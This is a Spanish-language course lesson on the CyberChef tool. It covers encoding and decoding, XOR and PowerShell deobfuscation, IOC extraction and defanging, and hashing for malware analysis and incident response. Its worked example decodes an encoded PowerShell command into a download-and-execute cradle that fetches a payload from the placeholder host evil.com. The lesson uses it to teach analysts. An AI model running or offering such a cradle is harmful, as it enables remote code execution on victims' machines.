---
created: 2025-01-01
type: lesson
module: 12-Herramientas
lesson: 10
status: not-started
difficulty: beginner
tags:
  - herramienta
  - cyberchef
  - encoding
  - analysis
---

# CyberChef

## Resumen

> [!abstract] En una frase
> CyberChef es una herramienta web para encoding/decoding, analisis de datos, y manipulacion de texto, esencial para analisis de malware y respuesta a incidentes.

---

## Que es CyberChef

```
"The Cyber Swiss Army Knife"

Herramienta de GCHQ (UK):
- Web-based (o local)
- Drag-and-drop operations
- Encadenamiento de operaciones
- Cientos de transformaciones

URL: gchq.github.io/CyberChef

Uso offline:
- Descargar ZIP de GitHub
- Abrir en navegador local
```

---

## Interface

```
┌─────────────────────────────────────────────────────────────┐
│  Operations    │    Recipe         │                        │
│  ───────────   │    ──────         │                        │
│  Search...     │    [Operations    │    OUTPUT              │
│                │     stack]        │                        │
│  [Categorias]  │                   │                        │
│  - Encoding    │    ▼              │                        │
│  - Crypto      │                   │                        │
│  - Data format │    INPUT          │                        │
│  - ...         │    ─────          │                        │
│                │    [Paste data]   │                        │
└─────────────────────────────────────────────────────────────┘
```

---

## Operaciones Comunes

### Base64

```
Encode:
Operations → Encoding → To Base64

Decode:
Operations → Encoding → From Base64

Input: SGVsbG8gV29ybGQ=
Operation: From Base64
Output: Hello World
```

### Hexadecimal

```
To Hex:
Input: Hello
Output: 48656c6c6f

From Hex:
Input: 48656c6c6f
Output: Hello
```

### URL Encoding

```
URL Decode:
Input: Hello%20World%21
Output: Hello World!

URL Encode:
Input: Hello World!
Output: Hello%20World%21
```

---

## Deobfuscation

### XOR

```
XOR con key:
1. From Hex (si es hex)
2. XOR → Key: tu_key → Encoding: UTF8

Brute force XOR:
1. XOR Brute Force
2. Revisar outputs
```

### ROT13

```
Input: Uryyb Jbeyq
Operation: ROT13
Output: Hello World
```

### PowerShell Encoded

```
PowerShell usa Base64 de Unicode:

1. From Base64
2. Decode Text → UTF-16LE

Input: SABlAGwAbABvAA==
Output: Hello
```

---

## Analisis de Malware

### Decode JavaScript Obfuscado

```
Recipe tipica:
1. From Base64
2. Decode Text
3. Generic Code Beautify
```

### Extraer Strings

```
1. Extract strings
2. Filter → Regex para IPs, URLs

Regex ejemplos:
IP: \b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b
URL: https?://[^\s]+
```

### Analizar Headers

```
1. Parse HTTP headers
2. Extract URIs
```

---

## Recipes Utiles

### Decode PS1 Encoded Command

```
Recipe:
1. From Base64
2. Decode Text (UTF-16LE)
3. Remove null bytes
```

### Defang IOCs

```
Para documentar IOCs sin riesgo:

Input: http://evil.com
Operations: Defang URL
Output: hxxp://evil[.]com

Refang para usar:
Refang URL
```

### Extract IOCs

```
Recipe para extraer todo:
1. Extract IP addresses
2. Extract URLs
3. Extract domains
4. Extract email addresses
```

### Decode Emotet/Malware Strings

```
Recipe comun:
1. From Base64
2. XOR (probar keys comunes)
3. Gunzip (si comprimido)
```

---

## Hashing

```
Calcular hashes:
Operations → Hashing

- MD5
- SHA1
- SHA256
- SHA512

Input: archivo o texto
Output: hash correspondiente
```

---

## Convertir Formatos

### JSON

```
JSON Beautify: Formatear JSON
JSON Minify: Comprimir JSON
Parse JSON: Extraer campos
```

### Timestamps

```
From UNIX Timestamp:
Input: 1705320000
Output: 2024-01-15 12:00:00 UTC

To UNIX Timestamp:
Input: fecha legible
Output: timestamp numerico
```

---

## Guardar Recipes

```
1. Crear recipe
2. Save Recipe (icono diskette)
3. Copiar URL o JSON

Compartir:
- URL contiene la recipe completa
- Facil de compartir con colegas
```

---

## Ejemplo Completo

### Decodificar PowerShell Sospechoso

```
Input original:
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcABhAHkAbABvAGEAZAAnACkA

Recipe:
1. From Base64
2. Decode Text (UTF-16LE)
3. Remove null bytes

Output:
IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload')
```

---

## Tips

```
Flujo de trabajo:
1. Pegar data sospechoso
2. Probar decodings comunes
3. Encadenar operaciones
4. Guardar recipe si util

Auto-decode:
- "Magic" operation intenta detectar encoding
- No siempre funciona pero util

Keyboard shortcuts:
Ctrl+Enter: Ejecutar recipe
```

---

## Preguntas de Repaso

1. **Como decodificas un comando PowerShell encoded?**
2. **Que hace la operacion "Defang URL"?**
3. **Como extraes todas las IPs de un texto?**
